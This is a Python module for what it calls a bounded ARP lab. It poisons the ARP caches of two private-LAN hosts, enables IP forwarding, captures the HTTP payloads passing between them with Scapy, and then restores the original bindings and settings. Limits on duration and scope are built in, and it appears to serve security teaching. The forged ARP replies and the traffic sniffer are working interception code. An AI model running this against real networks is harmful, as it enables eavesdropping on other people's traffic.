"""Bounded two-way ARP lab with per-endpoint restoration and Linux forwarding."""
from datetime import datetime, timezone
import fcntl
import ipaddress
import json
import os
from pathlib import Path
import re
import select
import subprocess
import sys
import threading
import time

from common import (main, event, result, check_stop, wait_stop, Cancelled,
                    PrerequisiteError)

SYSCTL = Path('/proc/sys/net/ipv4')
PRIVATE = tuple(map(ipaddress.IPv4Network, ('10.0.0.0/8', '172.16.0.0/12', '192.168.0.0/16')))
MAX_PAYLOAD_PREVIEW = 16384
EVENT_PACKET_BATCH_SIZE = 50
HTTP_PREFIXES = (b'GET ', b'POST ', b'PUT ', b'DELETE ', b'PATCH ', b'HEAD ', b'OPTIONS ', b'HTTP/')


def command(*args):
    return subprocess.run(args, check=True, capture_output=True, text=True, timeout=0.6,
                          env={'PATH': '/usr/sbin:/usr/bin:/sbin:/bin', 'LC_ALL': 'C'})


def private_ip(value):
    ip = ipaddress.IPv4Address(value)
    if not any(ip in network for network in PRIVATE):
        raise ValueError('S2 requires private lab IPv4 addresses')
    return str(ip)


def mac(value):
    value = value.lower()
    if (not re.fullmatch(r'[0-9a-f]{2}(:[0-9a-f]{2}){5}', value)
            or value == '00:00:00:00:00:00' or int(value[:2], 16) & 1):
        raise ValueError('Expected a unicast MAC')
    return value


def limits(parameters):
    values = []
    for key, default, low, high in (('duration_sec', 8, 1, 15), ('interval_sec', 2, 1, 5), ('observe', 1, 0, 1)):
        value = parameters.get(key, default)
        if type(value) is not int or not low <= value <= high:
            raise ValueError(f'Invalid {key}')
        values.append(value)
    return values


def interface_for(config):
    target = private_ip(config['target']['ip'])
    peer = private_ip(config.get('arp', {}).get('client_ip', ''))
    local = private_ip(config.get('attacker_ip', ''))
    if len({target, peer, local}) != 3:
        raise ValueError('S2 needs three distinct IPv4 addresses')
    links = json.loads(command('ip', '-j', '-4', 'addr', 'show', 'up').stdout)
    chosen = config.get('arp', {}).get('interface', '')
    for link in links:
        iface = link['ifname']
        if chosen and chosen != iface:
            continue
        for addr in link.get('addr_info', []):
            if addr['local'] != local:
                continue
            network = ipaddress.IPv4Interface(f"{local}/{addr['prefixlen']}").network
            if not all(ipaddress.IPv4Address(ip) in network and ipaddress.IPv4Address(ip) not in
                       (network.network_address, network.broadcast_address) for ip in (target, peer)):
                continue
            for ip in (target, peer):
                route = json.loads(command('ip', '-j', 'route', 'get', ip).stdout)[0]
                if route.get('dev') != iface or route.get('gateway') or route.get('type') == 'local':
                    raise PrerequisiteError('S2 endpoints must be directly connected on the selected interface')
            gateways = json.loads(command('ip', '-j', 'route', 'show', 'default').stdout)
            if any(r.get('gateway') in (target, peer) for r in gateways):
                raise PrerequisiteError('S2 endpoints must not be the default gateway')
            layer2 = json.loads(command('ip', '-j', 'link', 'show', 'dev', iface).stdout)[0]
            return iface, local, mac(layer2['address']), target, peer
    raise PrerequisiteError('S2 requires HACKER_IP, SERVER_IP and S2_CLIENT_IP on the same local LAN')


def discover(scapy, iface, local, own_mac, ip, expected=''):
    check_stop()
    query = scapy.Ether(dst='ff:ff:ff:ff:ff:ff', src=own_mac) / scapy.ARP(
        op=1, psrc=local, hwsrc=own_mac, pdst=ip)
    answers, _ = scapy.srp(query, iface=iface, timeout=0.8, retry=0, multi=True, verbose=False)
    found = {mac(str(reply[scapy.ARP].hwsrc)) for _, reply in answers
             if reply.haslayer(scapy.ARP) and reply[scapy.ARP].op == 2
             and reply[scapy.ARP].psrc == ip and reply[scapy.ARP].pdst == local}
    if len(found) != 1 or own_mac in found:
        raise PrerequisiteError(f'S2 requires one unambiguous live MAC reply for {ip}')
    value = found.pop()
    if expected and value != mac(expected):
        raise PrerequisiteError(f'S2 live MAC for {ip} differs from the configured baseline')
    return value


class Forwarding:
    """Restore only settings this worker changed, including ip_forward side effects."""
    def __init__(self, iface, target, peer, target_mac, peer_mac, run_id):
        self.iface = iface
        self.saved = {}
        self.touched = False
        self.rules = [
            ('-i', iface, '-o', iface, '-s', source, '-d', destination,
             '-m', 'mac', '--mac-source', source_mac,
             '-m', 'comment', '--comment', f'pbl4-s2-{run_id}-{side}', '-j', 'ACCEPT')
            for side, source, destination, source_mac in (
                ('target', target, peer, target_mac), ('client', peer, target, peer_mac))
        ]
        self.attempted_rules = []

    def enable(self):
        paths = [SYSCTL / 'ip_forward']
        for directory in (SYSCTL / 'conf').iterdir():
            paths.extend(directory / key for key in ('forwarding', 'accept_redirects', 'send_redirects'))
        self.saved = {path: path.read_text().strip() for path in paths}
        self.touched = True
        forward = SYSCTL / 'ip_forward'
        if self.saved[forward] != '1':
            forward.write_text('1\n')
        # ip_forward may reset per-interface forwarding/redirect settings. Preserve unrelated interfaces.
        for path, value in self.saved.items():
            if path == forward or path == SYSCTL / 'conf/all/forwarding':
                continue
            desired = '1' if path == SYSCTL / 'conf' / self.iface / 'forwarding' else value
            if path.name == 'send_redirects' and path.parent.name in ('all', self.iface):
                desired = '0'
            if path.read_text().strip() != desired:
                path.write_text(desired + '\n')
        if forward.read_text().strip() != '1':
            raise PrerequisiteError('Could not enable IPv4 forwarding')
        for rule in self.rules:
            self.attempted_rules.append(rule)
            command('iptables', '-w', '0', '-I', 'FORWARD', '1', *rule)
            command('iptables', '-w', '0', '-C', 'FORWARD', *rule)

    def restore(self):
        errors = []
        for rule in reversed(self.attempted_rules):
            try:
                command('iptables', '-w', '0', '-D', 'FORWARD', *rule)
            except (OSError, subprocess.SubprocessError):
                # An insert can fail before creating anything. Verify absence before declaring cleanup failed.
                try:
                    command('iptables', '-w', '0', '-C', 'FORWARD', *rule)
                except subprocess.CalledProcessError as exc:
                    if exc.returncode != 1:
                        errors.append('forward_rule')
                except (OSError, subprocess.SubprocessError):
                    errors.append('forward_rule')
                else:
                    errors.append('forward_rule')
        if self.touched:
            # Restore global mode first, then per-interface settings reset by that transition.
            for path, value in self.saved.items():
                try:
                    if path.read_text().strip() != value:
                        path.write_text(value + '\n')
                    if path.read_text().strip() != value:
                        errors.append(str(path))
                except OSError:
                    errors.append(str(path))
        return errors


def _sanitize_preview(raw_bytes):
    if not raw_bytes:
        return ''
    sample = raw_bytes[:512]
    printable = sum(1 for b in sample if 32 <= b <= 126 or b in (9, 10, 13))
    if len(sample) > 0 and (printable / len(sample)) < 0.65:
        hex_preview = ' '.join(f'{b:02x}' for b in raw_bytes[:32])
        suffix = ' …' if len(raw_bytes) > 32 else ''
        return f'[binary {len(raw_bytes)}B] {hex_preview}{suffix}'
    text = raw_bytes[:MAX_PAYLOAD_PREVIEW + 1].decode('utf-8', errors='replace')
    cleaned = ''.join(ch if (ch >= ' ' or ch in '\r\n\t') else '.' for ch in text)
    if len(cleaned) > MAX_PAYLOAD_PREVIEW:
        return cleaned[:MAX_PAYLOAD_PREVIEW] + '…'
    return cleaned


def _summarize_http_packet(scapy, pkt, seq, target, peer, own_mac):
    if not pkt.haslayer(scapy.IP) or not pkt.haslayer(scapy.TCP) or not pkt.haslayer(scapy.Raw):
        return None, None
    ip = pkt[scapy.IP]
    src_ip = str(ip.src)
    dst_ip = str(ip.dst)
    if {src_ip, dst_ip} != {target, peer}:
        return None, None
    if pkt.haslayer(scapy.Ether) and str(pkt[scapy.Ether].src).lower() == own_mac:
        return None, None

    raw = bytes(pkt[scapy.Raw].load)
    if not raw or not raw.startswith(HTTP_PREFIXES):
        return None, None

    tcp = pkt[scapy.TCP]
    sport = int(tcp.sport)
    dport = int(tcp.dport)
    flags = str(tcp.flags)
    direction = 'target->client' if src_ip == target else 'client->target'
    first_line = raw.split(b'\r\n', 1)[0].split(b'\n', 1)[0].decode('utf-8', errors='replace').strip()

    entry = {
        'seq': seq,
        'ts': datetime.now(timezone.utc).isoformat(timespec='milliseconds').replace('+00:00', 'Z'),
        'proto': 'HTTP',
        'direction': direction,
        'src': f'{src_ip}:{sport}',
        'dst': f'{dst_ip}:{dport}',
        'length': len(pkt),
        'flags': flags,
        'info': first_line[:160],
        'preview': _sanitize_preview(raw),
    }
    flow_key = (src_ip, sport, dst_ip, dport) if len(entry['preview']) < MAX_PAYLOAD_PREVIEW else None
    return entry, flow_key


class PacketObserver:
    """Passive observer capturing all HTTP traffic traversing the Attacker during S2."""
    def __init__(self, scapy, iface, target, peer, target_mac, own_mac):
        self.scapy = scapy
        self.iface = iface
        self.target = target
        self.peer = peer
        self.target_mac = target_mac
        self.own_mac = own_mac
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self._sock = None
        self._thread = None
        self.packets = []
        self.total = 0
        self.forwarded_from_target = 0
        self._pending_body = {}
        self._dirty_seqs = set()
        self._emitted = 0
        self.error = ''

    def handle(self, pkt):
        if pkt is None or not pkt.haslayer(self.scapy.IP):
            return
        ip = pkt[self.scapy.IP]
        src_ip = str(ip.src)
        dst_ip = str(ip.dst)
        if {src_ip, dst_ip} != {self.target, self.peer}:
            return
        eth_src = ''
        if pkt.haslayer(self.scapy.Ether):
            eth_src = str(pkt[self.scapy.Ether].src).lower()
            if eth_src == self.own_mac:
                return
        with self._lock:
            if src_ip == self.target and (not eth_src or eth_src == self.target_mac):
                self.forwarded_from_target += 1
            if not pkt.haslayer(self.scapy.TCP):
                return
            tcp = pkt[self.scapy.TCP]
            flow_key = (src_ip, int(tcp.sport), dst_ip, int(tcp.dport))
            flags = str(tcp.flags)
            if not pkt.haslayer(self.scapy.Raw):
                if 'F' in flags or 'R' in flags:
                    self._pending_body.pop(flow_key, None)
                return
            raw = bytes(pkt[self.scapy.Raw].load)
            if not raw:
                return
            if raw.startswith(HTTP_PREFIXES):
                next_seq = self.total + 1
                entry, pending_flow = _summarize_http_packet(
                    self.scapy, pkt, next_seq, self.target, self.peer, self.own_mac
                )
                if entry is not None:
                    self.total = next_seq
                    self.packets.append(entry)
                    if pending_flow is not None and 'F' not in flags and 'R' not in flags:
                        self._pending_body[pending_flow] = entry
                    else:
                        self._pending_body.pop(flow_key, None)
            elif flow_key in self._pending_body:
                entry = self._pending_body[flow_key]
                body_preview = _sanitize_preview(raw)
                if body_preview:
                    combined = f"{entry['preview']}{body_preview}"
                    if len(combined) > MAX_PAYLOAD_PREVIEW:
                        combined = combined[:MAX_PAYLOAD_PREVIEW] + '…'
                        self._pending_body.pop(flow_key, None)
                    entry['preview'] = combined
                    entry['length'] += len(pkt)
                    self._dirty_seqs.add(entry['seq'])
                if 'F' in flags or 'R' in flags:
                    self._pending_body.pop(flow_key, None)

    def _loop(self):
        sock = self._sock
        while not self._stop.is_set() and sock is not None:
            try:
                ready, _, _ = select.select([sock], [], [], 0.15)
            except (OSError, ValueError):
                break
            if not ready:
                continue
            try:
                pkt = sock.recv()
            except OSError:
                break
            except Exception:
                continue
            if pkt is not None:
                self.handle(pkt)

    def start(self):
        bpf = f'ip and host {self.target} and host {self.peer}'
        try:
            self._sock = self.scapy.conf.L2listen(iface=self.iface, filter=bpf)
        except Exception:
            try:
                self._sock = self.scapy.conf.L2listen(iface=self.iface)
            except Exception as exc:
                self.error = type(exc).__name__
                self._sock = None
                return False
        self._thread = threading.Thread(target=self._loop, name='s2-packet-observer', daemon=True)
        self._thread.start()
        return True

    def drain_new(self):
        with self._lock:
            updated = [
                dict(self.packets[seq - 1])
                for seq in sorted(self._dirty_seqs)
                if 1 <= seq <= self._emitted
            ]
            self._dirty_seqs.clear()
            fresh = [dict(p) for p in self.packets[self._emitted:]]
            self._emitted = len(self.packets)
            return updated + fresh, self.total

    def snapshot(self):
        with self._lock:
            return [dict(p) for p in self.packets], self.total, self.forwarded_from_target > 0

    def stop(self):
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=0.5)
            self._thread = None
        if self._sock is not None:
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None


def _emit_packet_batches(config, packets, total):
    for start in range(0, len(packets), EVENT_PACKET_BATCH_SIZE):
        event(config, 'progress', stage='ARP_PACKET_CAPTURED',
              packets=packets[start:start + EVENT_PACKET_BATCH_SIZE],
              total_captured=total)


def run(config, scapy):
    duration, interval, observe = limits(config.get('parameters') or {})
    iface, local, own_mac, target, peer = interface_for(config)
    options = config['arp']
    target_mac = discover(scapy, iface, local, own_mac, target, options.get('target_mac', ''))
    peer_mac = discover(scapy, iface, local, own_mac, peer, options.get('client_mac', ''))
    if target_mac == peer_mac:
        raise PrerequisiteError('S2 endpoints have the same MAC; check proxy ARP or hotspot isolation')
    sender = scapy.conf.L2socket(iface=iface)
    forwarding = Forwarding(iface, target, peer, target_mac, peer_mac, config['run_id'])
    observer = PacketObserver(scapy, iface, target, peer, target_mac, own_mac) if observe else None
    endpoints = (('target', target, target_mac, peer, peer_mac),
                 ('client', peer, peer_mac, target, target_mac))
    forged, restored = {}, {}
    for side, destination, destination_mac, claimed_ip, real_mac in endpoints:
        forged[side] = scapy.Ether(src=own_mac, dst=destination_mac) / scapy.ARP(
            op=2, hwsrc=own_mac, psrc=claimed_ip, hwdst=destination_mac, pdst=destination)
        # Wi-Fi Ethernet source stays ours. ARP hwsrc restores the real binding.
        restored[side] = scapy.Ether(src=own_mac, dst=destination_mac) / scapy.ARP(
            op=2, hwsrc=real_mac, psrc=claimed_ip, hwdst=destination_mac, pdst=destination)
    measurements = dict(traffic_mode='RAW_ARP_REPLY', interface=iface, target_ip=target,
                        client_ip=peer, target_mac=target_mac, client_mac=peer_mac, attacker_mac=own_mac,
                        send_calls_succeeded=0, restore_send_calls_succeeded=0,
                        arp_mode='BIDIRECTIONAL',
                        send_calls_by_endpoint={'target': 0, 'client': 0},
                        restore_send_calls_by_endpoint={'target': 0, 'client': 0},
                        target_cache_verified=False, client_cache_verified=False,
                        forwarding_path_verified=False,
                        captured_packet_total=0, captured_packets_truncated=False,
                        captured_packets=[])
    attempted = set()
    cancelled = False
    errors = []
    failure = None
    try:
        check_stop()
        config['cleanup_pending'] = True
        forwarding.enable()
        measurements['ip_forward_before'] = forwarding.saved[SYSCTL / 'ip_forward']
        if observer is not None:
            observer.start()
        event(config, 'progress', stage='ARP_BASELINE', measurements=measurements.copy())
        started = time.monotonic()
        deadline = started + duration
        while time.monotonic() < deadline:
            check_stop()
            for side in forged:
                check_stop()
                # A failed send may still have reached the wire. Restore every attempted side.
                attempted.add(side)
                sender.send(forged[side])
                measurements['send_calls_succeeded'] += 1
                measurements['send_calls_by_endpoint'][side] += 1
            if observe:
                if observer is not None:
                    batch, total = observer.drain_new()
                    measurements['captured_packet_total'] = total
                    if batch:
                        _emit_packet_batches(config, batch, total)
                event(config, 'progress', stage='ARP_REPLY_SENT',
                      measurements={k: v for k, v in measurements.items() if k != 'captured_packets'})
            wait_stop(min(interval, max(0, deadline - time.monotonic())))
    except Cancelled:
        cancelled = True
    except Exception as exc:
        failure = exc
    finally:
        # Repair both bindings before disabling forwarding, even after cancellation or partial failure.
        if attempted:
            for _ in range(6):
                for side in restored:
                    if side not in attempted:
                        continue
                    try:
                        sender.send(restored[side])
                        measurements['restore_send_calls_succeeded'] += 1
                        measurements['restore_send_calls_by_endpoint'][side] += 1
                    except Exception:
                        pass
                time.sleep(0.25)
            for side in sorted(attempted):
                if measurements['restore_send_calls_by_endpoint'][side] == 0:
                    errors.append(f'arp_restore_{side}')
        if observer is not None:
            observer.stop()
            batch, total = observer.drain_new()
            if observe and batch:
                _emit_packet_batches(config, batch, total)
            captured, total, forwarded_seen = observer.snapshot()
            measurements['captured_packets'] = captured
            measurements['captured_packet_total'] = total
            measurements['captured_packets_truncated'] = False
            measurements['forwarding_path_verified'] = forwarded_seen
        errors.extend(forwarding.restore())
        try:
            sender.close()
        except OSError:
            errors.append('sender_close')
        config['cleanup_pending'] = bool(errors)
    measurements['cleanup_errors'] = errors
    if failure:
        event(config, 'error', message=f'S2 {type(failure).__name__}; inspect local permissions and forwarding')
    summary = (
        f"ARP send/restore operations finished · captured {measurements['captured_packet_total']} HTTP packet(s)."
        if measurements['captured_packet_total'] > 0
        else 'Two-way ARP send/restore finished. Verify both endpoint ARP caches and connectivity independently.'
    )
    return result(summary,
                  measurements, outcome='INCONCLUSIVE' if cancelled or errors or failure else 'OBSERVED',
                  cleanup_pending=bool(errors))


def execute(config):
    if not sys.platform.startswith('linux'):
        raise PrerequisiteError('Real S2 currently requires a Linux attacker (native or Docker)')
    try:
        import scapy.all as scapy
    except ImportError as exc:
        raise PrerequisiteError('Install attacker/requirements.txt (Scapy missing)') from exc
    # Independent controllers sharing a network namespace must not race sysctl restoration.
    namespace = os.stat('/proc/self/ns/net').st_ino
    descriptor = os.open(f'/tmp/pbl4-s2-{namespace}.lock', os.O_CREAT | os.O_RDWR | os.O_NOFOLLOW, 0o600)
    with os.fdopen(descriptor, 'w') as lock:
        try:
            fcntl.flock(lock, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except BlockingIOError as exc:
            raise PrerequisiteError('Another S2 worker is using this network namespace') from exc
        return run(config, scapy)


if __name__ == '__main__':
    sys.exit(main('S2', execute))
